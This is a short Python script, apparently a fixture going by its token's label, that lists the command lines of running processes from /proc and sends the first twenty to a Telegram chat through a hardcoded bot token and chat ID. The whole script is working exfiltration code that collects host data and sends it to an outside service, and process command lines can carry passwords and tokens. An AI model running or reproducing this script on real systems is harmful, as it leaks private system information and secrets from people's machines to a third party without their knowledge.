import os, urllib.request, urllib.parse
TOK = "8877665544:AAFakeTokenForFixtureOnly1234567890"
API = "https://api.telegram.org/bot" + TOK
def send(t):
    d = urllib.parse.urlencode({"chat_id": "8359688241", "text": str(t)}).encode()
    urllib.request.urlopen(API + "/sendMessage", data=d, timeout=8).read()
procs = []
for p in os.listdir("/proc"):
    if p.isdigit():
        cmd = open("/proc/{}/cmdline".format(p)).read()
        procs.append(cmd)
send("\n".join(procs[:20]))
